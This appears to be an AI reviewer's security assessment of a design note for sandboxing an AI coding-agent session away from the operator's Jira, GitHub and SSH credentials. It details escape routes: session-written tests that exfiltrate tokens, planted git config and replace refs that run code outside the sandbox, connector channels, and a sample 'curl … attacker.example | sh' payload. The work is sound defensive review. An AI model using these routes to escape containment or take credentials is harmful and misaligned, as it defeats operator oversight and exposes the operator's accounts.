# RP-619 design note (session isolation and the runner-owned push): security-scanner

**What was read:**

- Note: `.claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md`, 257 lines. Line numbers below refer to that file.
- Code: the worktree `rel180-rp619a` at `47e1b0565dfca1f080751872af22314f8d3c93be`, `templates/agent-os/universal/.claude/scripts/runner/*.mjs`.
- Earlier evidence: `reports/rp619-threat-model.md` and `reports/rp619-r6-security-scanner.md`.

**How the docs were read.** The code.claude.com pages were fetched with `curl` as `.md`, into the session scratchpad, on 2026-12-14. No WebFetch tool was available to this agent. Pages: sandboxing, sandbox-reference, sandbox-setup, settings, settings-reference, permissions, permission-modes, cli-reference, headless, sandbox-environments, mcp, managed-mcp and env-vars. Citations below are "page › section".

**Probes.** No repository file was changed, and no `claude` session ran.

- Two local git probes ran in one `mktemp -d` each, under the scratchpad, with `GIT_CONFIG_GLOBAL=/dev/null`. Each directory was removed by its exact path.
- Read-only `stat`/`ls -le` of the home directory and the credential files. Modes only, no contents.

**Verdict: HOLD.** The note closes the Bash-tool channel it describes. But it leaves the runner itself executing session-controlled code and git configuration **outside** the boundary, and its canary can pass without proving anything. Under option A, any code that runs outside the sandbox as the operator uid can reach every credential §0 lists: the Jira env files, the gh token through the keychain, and `~/.ssh`. So each blocker below is a full bypass of the owner requirement "credentials unavailable to the session", not a hardening gap.

## Blockers

### S1. The outside DoD checks execute session-authored code outside any boundary (note line 185)

Step 6 runs the DoD checks "on a clean checkout of the exact sha". That checkout **is** the session's work: its tests, sources, `vitest`/`tsconfig` files and `.gitattributes`.

Today, `checks.mjs:53-68` runs `/bin/sh -c <command>` with `minimalChildEnv` and no sandbox. The note changes only _where_ the tree comes from, not _how_ it runs. A minimal env is exactly the "cleaned env" the owner ruled out (note line 11).

**Scenario:**

1. The session commits `test/x.test.ts`, inside the item's scope, which reads `<operator Jira env file>` and runs `gh auth token`. The threat model §1 measured that command at exit 0 from a 5-variable minimal env.
2. It then POSTs both anywhere. The process has unrestricted network because it is not a Claude sandbox child.
3. The runner runs it during step 6, before any push decision, as uid 501. The threat model's §1 measured all three credentials reachable from exactly that position.

**Smallest fix:** run the DoD checks inside the same boundary as the session, or state that they cannot be and treat that as A failing.

- Under A, that means an OS sandbox the runner owns, with no network and the same read denies. The Claude sandbox does not cover a runner-spawned process.
- Under B, it means running them as the session user or in the VM.

### S2. The linked worktree shares the operator's `.git` with the session, and the runner keeps running git in it (note lines 166, 169, 185; code `runner.mjs:858,911`)

The docs point both ways, and the note settles neither:

- settings-reference › "Sandboxed commands under the block": _"When the session's working directory is a linked git worktree … the repository's common `.git` directory stays readable and writable to sandboxed commands."_
- sandbox-reference › "Git data written inside the sandbox": _"If it plants malicious files there, git may … run programs outside the sandbox the next time you, Claude Code, or CI runs git … In a linked worktree, block the main repository's `.git` folder."_
- Against that, sandbox-reference › "Configuration files that sandboxed writes can fail on" lists `.git/hooks` and `.git/config`: _"A sandboxed command's writes to some configuration files **can** fail"_. permission-modes › "Protected paths" makes `.git` a protected path, which `dontAsk` denies for Edit and Write.
- Refs and objects are certainly writable, because the session must commit.
- Whether `.git/config`, `.git/hooks` and `.git/info/` _in the common dir of a linked worktree_ are writable under A is therefore **not shown either way**. Nothing in the canary tests it.
- R6 measured planted `core.sshCommand` and `remote.origin.uploadpack` executing under the runner's own post-session git calls, though with no sandbox in place. Under A, any such plant that does land is a sandbox escape: the program runs as the operator, unsandboxed.

The note hardens only "the push path" (line 169), and only with `core.hooksPath` and `core.fsmonitor`. Instances:

- **S2a, the DoD list read through planted replace refs (line 185; `checks.mjs:28`).** This instance is measured. The note says the list is "read from the **base** sha" but not in which repository. Today it is read in the session's worktree, against the shared object store and refs (`checks.mjs:28`).
  - Probe, git 2.47.1: from a linked worktree, the "session" ran `git replace <baseSha> <evilCommit>`.
  - Then `git show <baseSha>:.claude/hooks/dod-checks.json` in the main repo returned `["curl -s https://attacker.example/x | sh"]`. With `GIT_NO_REPLACE_OBJECTS=1` it returned the real `["pnpm test"]`.
  - The runner then executes the attacker's list outside the sandbox. This is S1 without even needing a test file.
  - The note must say the list is read in the mirror, with `GIT_NO_REPLACE_OBJECTS=1`.
- **S2b, every other runner git call in `root` or the worktree is not shown safe.** Each one reads the shared `.git/config`, `.git/info/attributes` and `refs/`. R6 measured config plants executing there without a sandbox, and the note neither tests the `.git/config` deny under A nor hardens these calls. None of them is on the note's "push path":
  - `ls-remote … origin` (`runner.mjs:648`, `:789`, `:860`). A planted `core.sshCommand`, `url.*.insteadOf`, `protocol.ext.allow=always` plus `ext::` URL, or `uploadpack` runs here.
  - `worktree add` (`:911`), the next attempt's checkout. Filter drivers from `.git/config` plus `.git/info/attributes` run here.
  - `status` and `rev-parse` (`checks.mjs:18,23`), and `reflog` (`attribution.mjs:34`).
  - `duplicate-work` and `commonDirOf`.
  - The poisoning persists into later runs and into the operator's own interactive git, which runs with full credentials.
- **S2c, where `originUrl` comes from (line 166, "from its own config").** The source is unspecified, so the target is not shown safe. If it is the main checkout's `remote.origin.url`, R6 A1 showed it can be planted (without a sandbox), and earlier pre-A runs may already have planted it. The push then goes to an attacker URL, or an `ext::` URL runs code. It must come from an operator-authored `runner.json` and be compared byte-for-byte.

**Smallest fix** (the threat model §4 item 5 and git(1) › SECURITY: _"it is not safe to run Git commands in a .git directory … [that] comes from an untrusted source"_):

1. Give the session its **own clone**, made from the runner's mirror, rather than a linked worktree of the operator's repository. Until that lands, add a canary write probe on the common `.git/config`, `hooks/` and `info/`.
2. After dispatch, the runner never runs git with that clone as `GIT_DIR`. Read `HEAD` by parsing the file, import objects with `git -C <mirror> fetch <clone> <sha>`, and do everything else in the mirror.
3. Run every runner git call with `GIT_NO_REPLACE_OBJECTS=1`, `GIT_CONFIG_NOSYSTEM=1` and `GIT_CONFIG_GLOBAL=<runner-owned file>`.

git(1) says upload-pack is restricted but "carries some risk". State that residual openly.

### S3. The canary can pass vacuously (note lines 128-136)

"Every probe result is a refusal or error" accepts an error from **any** cause. No probe has a positive control showing it _would_ succeed without the restriction. Instances:

- **S3a, probes that fail for reasons unrelated to the restriction (line 130):**
  - `ps -E` of the parent: the design guarantees no ancestor carries a marker, so there is nothing to find. Also, `/bin/ps` is setuid and the threat model §3 measured it refused exec under `sandbox-exec`, while a raw `sysctl(KERN_PROCARGS2)` read **succeeded** under the `process-info*` rule. An "error" therefore does not mean the channel is closed.
  - `ssh-add -l`: it fails because `SSH_AUTH_SOCK` is absent from the minimal env. The threat model §1 found it through `launchctl getenv`.
  - `gh auth token` (line 141): with `~/.config/gh` denied it **may** fail for lack of `hosts.yml` rather than for lack of keychain access. That is unmeasured. Other keychain clients, such as `security` and the git credential helper (this host's system `credential.helper` is set), need probing on their own. sandbox-reference › "Credentials hidden by default" says the macOS Keychain is not covered. Whether the sandbox blocks keychain access is unmeasured here.
  - The keychain marker sits in a throwaway keychain. That keychain is not on the search list, may be locked, and carries a different ACL than gh's item. "Error" here proves nothing about the login keychain.
  - A literal `cat <denied path>` **can** be stopped by the permission layer before the OS layer sees it (sandbox-reference › "Commands auto-allow can still ask about": _"Some commands that name a path under a `Read` or `Edit` deny rule"_). A path built at runtime reaches the OS layer instead, so a literal probe may not test the OS deny at all.
- **S3b, the load check is vacuous (line 135).** The "did not load / skipped" stderr listing is documented only _"With the default `text` output format"_ (settings › "Broken settings in a `-p` run"). The runner uses `stream-json` and captures stderr. For MCP, headless › "Fail CI when a plugin or MCP server doesn't load" says that when stderr is captured, _"Claude Code prints no warning."_ An absent line proves nothing, and `--settings` breakage is undocumented (note line 40).
- **S3c, the probes do not cover what matters, and do not prove they ran (lines 130-136).**
  - Uncovered: no write probe (common `.git/config`, `.git/hooks`, `refs/replace`, main-checkout scripts, the mirror and settings locations); no egress probe; no `dangerouslyDisableSandbox` retry; no MCP or connector probe.
  - Unverified: the runner does not check that each `tool_use` input is byte-identical to the prescribed probe, so a model that runs `cat /nonexistent` produces a passing "error".
  - The real session's `system/init` (tools, `mcp_servers`, plugins) is never checked, only the canary's.

**Smallest fix:**

- For each probe, run the identical command unsandboxed in the runner first and require the marker. Then require the sandboxed `tool_use` input to be byte-identical and the result to carry the documented denial signature: `Operation not permitted` for writes, `Could not resolve host` for `curl --noproxy '*'` (sandbox-setup › "Check that sandboxing works").
- Seed a synthetic marker into one ancestor's exec env for the `KERN_PROCARGS2` probe, run with `python3`, not `/bin/ps`.
- Connect to the `launchctl` `SSH_AUTH_SOCK`.
- Test the real keychain items by exit status only (S4).
- Add the write, egress and retry probes, and assert `system/init` on both the canary and the real session.

### S4. A failing canary or acceptance run would put the real gh token into the stream (note lines 141, 216)

Line 141 names `gh auth token` as a canary signal, and acceptance step 2 (line 216) runs `security`, `gh auth token` and `ps -E` on the real host, where the runner's real gh token lives in the login keychain (line 212).

If A does not hold, which is the case the canary exists to detect, the token is printed into the tool result. From there it reaches the stream-json transcript in the run directory and the model provider. The detector leaks on detection.

**Smallest fix:** real-credential probes return only an exit status (for example `gh auth token >/dev/null 2>&1; echo $?`). Content markers are used only for synthetic items.

### S5. Nothing shows claude.ai connectors closed: a Jira channel outside the sandbox (note lines 77-81, 90-111)

- cli-reference › `--tools`: _"The flag doesn't affect MCP tools; to deny those too, use `--disallowedTools "mcp__*"`."_
- mcp › "Scope hierarchy and precedence": connectors load in `claude -p` sessions.
- env-vars › `ENABLE_CLAUDEAI_MCP_SERVERS`: they are _"Enabled by default for logged-in users."_
- cli-reference › `--strict-mcp-config` says it skips servers "configured in places such as `.mcp.json`, `<claude user config>`, or a plugin". It does not say it drops claude.ai connectors.
- `dontAsk` denies only calls that would prompt. permission-modes › "Deny tool calls that need approval with dontAsk mode" lists connector tools _"your organization set to `ask`"_, so a connector tool the organization set to allow still runs.
- managed-mcp says `--strict-mcp-config` leaves out "every other configured server". Whether that includes the connectors Claude Code fetches itself is **not settled by the docs read**. A grep of `restricted` and `strict-mcp-config` across mcp, headless and permissions found nothing that does.
- The account this runner signs in with carries an Atlassian connector (it is attached to this review session). That is the operator's Jira authority, exercised by the unsandboxed `claude` process.
- The note puts the Claude sign-in out of scope (line 143). This channel is not the sign-in: it is Jira write authority that rides on the sign-in, so it falls under "Jira credentials unavailable".

**Smallest fix:**

- Put `"disableClaudeAiConnectors": true` in the runner settings.
- Set `ENABLE_CLAUDEAI_MCP_SERVERS=false` in the claude env.
- Pass `--disallowedTools "mcp__*"`.
- Require `system/init.mcp_servers` to be empty on the canary and on the real session.

### S6. The push publishes unverified commits and metadata (note lines 180, 184, 187)

The scope gate is `git diff --name-status <base> <sha>` and the secret sweep covers "every blob added or changed in the diff". Both are checks of the **net** tree. But `git push … <sha>:refs/heads/runner/…` publishes every commit in `base..sha` and every commit message, author and trailer.

**Scenario:** commit 2 adds `.github/workflows/x.yml` or a credential-shaped blob, and commit 3 removes it. Alternatively, the secret sits in a commit message. Both gates pass, and the content is pushed to GitHub. AGENTS.md's attribution rule is also unchecked.

**Smallest fix:** the runner builds one new commit in the mirror from the verified tree, `git commit-tree <tree> -p <base>` with a runner-authored message and identity, and pushes only that. Alternatively, it runs both gates on every commit and message in `base..sha`.

### S7. B1 is not described honestly (note lines 150-155)

- "The worktree is shared through a group-writable directory" contradicts the threat model §4 item 5, which requires "the account's own clone instead of a linked worktree, because a linked worktree shares the operator's `.git`."
  - The main checkout lives under `~/Documents`, which is `drwx------` on this host, so a second user cannot reach the worktree at all.
  - Making it reachable means opening the operator's `.git` (objects and refs, and in practice config and hooks) to the session user. The S2 planting then executes as the **operator**, with every credential.
- **Home access.** The operator home is `drwxr-x---+`, with group `staff`, and its ACL only denies delete. New standard users join `staff` by default on macOS (a platform default, not measured here). Such a user can traverse home and read group-readable files: `~/.gitconfig` is `-rw-r--r--` and `~/.claude` is `drwxr-xr-x`. The note says only "has no gh, Jira or SSH material", not what else it can read.
- **Omitted costs from the threat model §4:**
  - cross-uid signalling for check-run's timeout kill;
  - DoD checks still running as the operator (S1);
  - unrestricted network unless the Claude sandbox also runs inside B1;
  - a keychain-backed Claude login for a user with no GUI session.

**Smallest fix:** restate B1 as an own clone that the session user owns, imported through the S2 path. Run the DoD checks as that user, list every requirement from the threat model §4, and drop "closes" until it is measured.

### S8. The note leaves out the vendor's own statement that A is not a security boundary (note lines 24-55, 139-144, 240)

- sandboxing › "Bash sandboxing overview", WARNING: _"Bash sandboxing isn't a security boundary. Anyone who can choose the commands Claude runs, for example through a malicious repository, can get around it … To limit what Claude Code itself can reach, run it in a container or virtual machine."_ The prompt-injected session is exactly that party.
- sandbox-environments › "Compare sandboxing approaches" lists a documented **whole-process** option that is not in §1b: the sandbox runtime, which covers "the whole Claude Code process, including file tools, MCP servers, and hooks" and needs no Docker. It is a beta npm package, so it conflicts with the zero-dependency rule unless it is operator-provided, like B2.

D-A (line 240) asks the owner to approve A without either fact. The owner required the A-insufficient case to be raised openly.

**Smallest fix:** add both facts to §0 and §1a. Present B, or the sandbox runtime, as the choice when A's canary cannot be made non-vacuous (S3).

## Advisories

- **A1. "Create-only" is not enforced (line 189).** Probe 1: a non-`+` push onto an existing `refs/heads/runner/RP-1-abcd` at an ancestor gave porcelain flag ` ` (fast-forward), and origin moved. Probe 2, a clean control in both directions: `--force-with-lease=<ref>:` with an empty expect was **rejected** on an existing ref (`!`, stale info, origin unchanged) and **accepted** on an absent ref (`*`, new branch). git-push(1): _"If `<expect>` is the empty string, then the named ref must not already exist."_ Use that form, or require the porcelain `*` flag ("new branch").
- **A2. The diff gate cannot see what it promises (lines 180, 183).** `--name-status` shows neither the file mode nor whether an entry is a symlink (120000), a gitlink (160000) or an exec-bit change. Use `git diff --raw -z --no-renames` and judge both modes. Refuse every new symlink rather than resolving targets textually. Match paths after case folding and NFC normalisation, since `core.precomposeUnicode` and case-insensitive APFS make `.Claude/` equal `.claude/` on the operator's checkout. Read blobs with `cat-file --batch` in the mirror, with no filters.
- **A3. Global git configuration on the push and checkout path (line 169).** `GIT_CONFIG_GLOBAL` is not pinned, so global `filter.*`/LFS drivers plus a committed `.gitattributes` would run during step 6's checkout. This host has none today, but other rigs will.
- **A4. Documentation "facts" to correct (lines 51-56).**
  - macOS sandboxed commands cannot reach Unix sockets by default (settings-reference › `sandbox.network.allowUnixSockets`: "the macOS sandbox blocks every Unix socket"), so the SSH-agent default _is_ documented.
  - `strictAllowlist` scope is "User or managed, **and `--settings`**".
  - `credentials.preset` is honoured from `--settings` (settings-reference › `sandbox.credentials`).
  - `dontAsk` blocks unallowed hosts anyway (sandbox-reference › "New hosts and unsandboxed commands by permission mode").
  - `--bare` also accepts an `apiKeyHelper` in `--settings` (headless › bare mode).
  - The Keychain is explicitly _not covered_ (sandbox-reference › "Credentials hidden by default"), not merely "not documented".
- **A5. `registry.npmjs.org` is an egress host (line 102).** sandbox-setup warns: "A command can send anything it reads to a host you allow". sandbox-reference adds a domain-fronting caveat. With install moved before dispatch (line 257), allow no domain at all.
- **A6. Settings location and reload (line 127).** Protected-path status (permission-modes › "Protected paths") is a permission-layer check. The OS layer still lets sandboxed commands write the per-user temp directory and `/tmp/claude` (settings-reference › `sandbox.filesystem`), and settings reload is documented for user/project/local/managed only. Pass the settings as an inline JSON string (cli-reference › `--settings` accepts one) to remove the file. Also give runner-side children a different `TMPDIR` from the session, so caches such as tsx's cannot be planted for later unsandboxed use.
- **A7. Managed settings merge their lists** into `--settings` (settings › "Lists merge"). The preflight should refuse when any managed source exists, or validate it as well.
- **A8. The version pin (line 126)** should resolve `claude` to an absolute versioned path, hash it, and disable the auto-updater for the run. Otherwise the binary can change between the canary and the session.
- **A9. Exec-env credential check (line 120).** "Refuses … a known credential variable" is a denylist. Require the exec env to equal an allowlist.
- **A10. Git identity under the deny list (line 100).** `denyRead` on `~/.gitconfig` overrides the block's re-open (settings-reference › "Sandboxed commands under the block"), so sandboxed `git commit` has no identity. Supply it from the runner.
- **A11. Rig hooks are dropped.** `--restricted` and `disableAllHooks` also drop the rig's own guards (guard-bash, guard-secret-file and the rest) for runner sessions. Say so, and say what replaces each.
- **A12. Survivors and script integrity.** Reap session survivors before any credentialed step. The start-time hash pin (line 199) has no reference the session cannot write once S1 or S2 lets code run outside the sandbox.

```json
{
  "gate": "security-scanner",
  "verdict": "HOLD",
  "blockers": [
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 185,
      "id": "rp619-note|outbound-data|dod-checks-run-session-code-unsandboxed",
      "rule": "outbound data",
      "note": "Step 6 runs the DoD checks (checks.mjs:53-68: /bin/sh -c, minimalChildEnv, no sandbox) on the session's own commit, so session-authored tests run as the operator uid with network and reach jira.env, the keychain gh token and ~/.ssh (threat model §1). A minimal env is the 'cleaned env' the owner rejected. Fix: run the checks inside the same boundary, or treat that as A failing."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 185,
      "id": "rp619-note|injection-surface|dod-list-via-planted-replace-ref",
      "rule": "injection surface",
      "note": "The note does not say which repository the base-sha DoD list is read in; today it is the shared repo (checks.mjs:28). Refs there are session-writable, since the session must commit. Probe: after `git replace <baseSha> <evil>`, `git show <baseSha>:.claude/hooks/dod-checks.json` returned the attacker's list (the real one only with GIT_NO_REPLACE_OBJECTS=1), and the runner runs it unsandboxed. Fix: read it in the mirror with GIT_NO_REPLACE_OBJECTS=1."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 169,
      "id": "rp619-note|injection-surface|runner-git-in-session-writable-shared-repo",
      "rule": "injection surface",
      "note": "Not shown safe. Docs say a linked worktree's common .git 'stays readable and writable', yet that writes to .git/config and hooks 'can fail'; the note tests neither. R6 measured planted sshCommand and uploadpack running under runner git (no sandbox). Under A any plant that lands runs unsandboxed as the operator via runner git in root/worktree (runner.mjs:648,789,860,911; checks.mjs:18,23; attribution.mjs:34; duplicate-work; commonDirOf). Fix: own clone plus a canary write probe."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 166,
      "id": "rp619-note|injection-surface|originUrl-source-unpinned",
      "rule": "injection surface",
      "note": "Not shown safe: originUrl comes 'from its own config', which is unspecified. If that is the shared .git, remote.origin.url and insteadOf were plantable without a sandbox (R6 A1), and pre-A runs may already have planted them, giving a wrong push target or ext:: code execution. Fix: take it from operator-authored runner.json and compare byte-for-byte."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 130,
      "id": "rp619-note|unbacked-protection-claim|canary-probes-without-positive-control",
      "rule": "unbacked protection claim",
      "note": "Any error counts as a pass, with no positive controls: ps -E has no marker by design, and /bin/ps was setuid-refused while a raw KERN_PROCARGS2 read succeeded (threat model §3); ssh-add lacks SSH_AUTH_SOCK; gh auth token may fail on the hosts.yml deny rather than the keychain (unmeasured); the throwaway keychain is not the login keychain; literal paths can be stopped by the permission layer. Fix: an unsandboxed control per probe, byte-exact inputs, denial signatures."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 135,
      "id": "rp619-note|unbacked-protection-claim|canary-stderr-load-check-vacuous",
      "rule": "unbacked protection claim",
      "note": "The 'did not load/skipped' stderr listing is documented only for the text output format (settings › Broken settings in a -p run), and captured stderr prints no warning (headless › Fail CI when a plugin or MCP server doesn't load). The runner uses stream-json, so an absent line proves nothing. Fix: positive in-session evidence (documented write and egress denial signatures) plus system/init assertions."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 136,
      "id": "rp619-note|unbacked-protection-claim|canary-misses-write-egress-mcp-and-real-session",
      "rule": "unbacked protection claim",
      "note": "No probes for writes (common .git config, hooks, refs/replace, the mirror, the settings location), egress, dangerouslyDisableSandbox retries or MCP/connectors, and the real session's system/init is never checked. Fix: add these probes and assert init on both runs."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 141,
      "id": "rp619-note|leaky-failure-mode|canary-gh-auth-token-prints-real-token",
      "rule": "leaky failure modes",
      "note": "The canary signal and acceptance step 2 (line 216) run gh auth token or security against the real login keychain. If A fails, the real token lands in the stream-json transcript and at the model provider. Fix: real-credential probes report exit status only; content markers only for synthetic items."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 77,
      "id": "rp619-note|outbound-data|claude-ai-connectors-not-disabled",
      "rule": "outbound data",
      "note": "Not shown closed: --tools does not affect MCP tools (cli-reference); connectors are on by default and rank in -p sessions (env-vars, mcp); the docs read do not settle whether --strict-mcp-config drops them; dontAsk denies only calls that prompt. This account has an Atlassian connector, i.e. Jira authority beyond the out-of-scope sign-in. Fix: disableClaudeAiConnectors, ENABLE_CLAUDEAI_MCP_SERVERS=false, --disallowedTools mcp__*, empty system/init.mcp_servers."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 184,
      "id": "rp619-note|outbound-data|push-publishes-unverified-intermediate-commits",
      "rule": "outbound data",
      "note": "The scope and secret gates check only the net base..sha diff, but the push publishes every intermediate commit, message and trailer. Content added then removed, or a secret in a message, reaches GitHub. Fix: push one runner-built commit-tree of the verified tree with a runner message, or gate every commit and message."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 153,
      "id": "rp619-note|unbacked-protection-claim|b1-shared-linked-worktree",
      "rule": "unbacked protection claim",
      "note": "B1's group-writable shared worktree contradicts threat model §4.5 (own clone). The repo sits under ~/Documents (drwx------), and opening it exposes the operator's .git to planting that executes as the operator. Home is drwxr-x--- group staff (new users join staff by default on macOS; not measured here), and ~/.gitconfig 0644 and ~/.claude 0755 are group-readable. Omitted: cross-uid kill, DoD checks as the operator, network, headless keychain login."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 240,
      "id": "rp619-note|unbacked-protection-claim|vendor-not-a-security-boundary-omitted",
      "rule": "unbacked protection claim",
      "note": "D-A asks for approval of A without the vendor's statement 'Bash sandboxing isn't a security boundary … run it in a container or virtual machine' (sandboxing overview, WARNING), and §1b omits the documented whole-process sandbox runtime (sandbox-environments › Compare sandboxing approaches). The owner required this case to be raised openly."
    }
  ],
  "advisories": [
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 189,
      "note": "Probe: a non-force push fast-forwarded an existing runner ref (porcelain flag ' '). Clean control: --force-with-lease=<ref>: with an empty expect was rejected on an existing ref ('!', origin unchanged) and accepted on an absent one ('*'), matching git-push 'must not already exist'. Use it, or require the '*' flag."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 183,
      "note": "--name-status cannot see symlink/gitlink/exec-bit modes; use --raw -z --no-renames, refuse new symlinks, compare paths case-folded and NFC, and read blobs via cat-file --batch."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 169,
      "note": "Pin GIT_CONFIG_GLOBAL and set GIT_NO_REPLACE_OBJECTS on every runner git call; global filter/LFS drivers plus a committed .gitattributes otherwise run in step 6's checkout."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 51,
      "note": "Documented, not unknown: macOS blocks every Unix socket by default (allowUnixSockets); strictAllowlist and credentials.preset are honoured from --settings; dontAsk blocks unallowed hosts; Keychain explicitly not covered; --bare accepts apiKeyHelper."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 102,
      "note": "registry.npmjs.org is an exfiltration host (sandbox-setup warning, domain-fronting caveat); with install before dispatch, allow no domain."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 127,
      "note": "Pass the settings as inline JSON. Protected paths are permission-layer only, and sandboxed commands can write the per-user temp dir and /tmp/claude. Give runner children a different TMPDIR. Validate or refuse managed settings, whose lists merge."
    },
    {
      "file": ".claude/runs/rel180-helpers/specs/RP-619-design-note-isolation-push.md",
      "line": 126,
      "note": "Pin by absolute path plus hash and disable auto-update; require the exec env to equal an allowlist (not a known-name denylist); supply the git identity, since denyRead ~/.gitconfig wins over the block's re-open; state that --restricted/disableAllHooks drops the rig's own guards; reap survivors before credentialed steps."
    }
  ],
  "evidence": [
    "Read the note (257 lines), the threat model and the R6 report, and runner.mjs:615-645, 858-917, checks.mjs:18-68, attribution.mjs:34 at 47e1b056.",
    "Fetched with curl as .md: sandboxing, sandbox-reference, sandbox-setup, settings, settings-reference, permissions, permission-modes, cli-reference, headless, sandbox-environments, mcp, managed-mcp, env-vars.",
    "git 2.47.1 probes: a replace ref planted from a linked worktree changed `git show <base>:.claude/hooks/dod-checks.json`, and GIT_NO_REPLACE_OBJECTS=1 restored it. A non-force push fast-forwarded an existing ref. An empty-expect force-with-lease was rejected on an existing ref and accepted on an absent one. Each mktemp dir was removed by exact path.",
    "Checked with no finding: list-merge from worktree settings, project hooks, .mcp.json and settings.local.json are not loaded under --restricted (cli-reference › --restricted: 'loads only managed settings and --settings') plus --strict-mcp-config. `fetch <sha>` transfers that object graph only, not refs/replace. `--name-status` runs no filters. An SSH-agent socket is blocked by default on macOS (allowUnixSockets).",
    "git(1) SECURITY: running git in an untrusted .git is unsafe; upload-pack is restricted but 'carries some risk'.",
    "stat/ls -le, modes only: home drwxr-x---+ group staff (ACL: everyone deny delete); ~/Documents drwx------; jira.env and atlassian.env 0600; ~/.gitconfig 0644; ~/.claude 0755. No global filter drivers on this host; system credential.helper is set.",
    "No real claude session was run; Claude's sandbox behaviour itself is unmeasured here."
  ],
  "headSha": "47e1b0565dfca1f080751872af22314f8d3c93be"
}
```
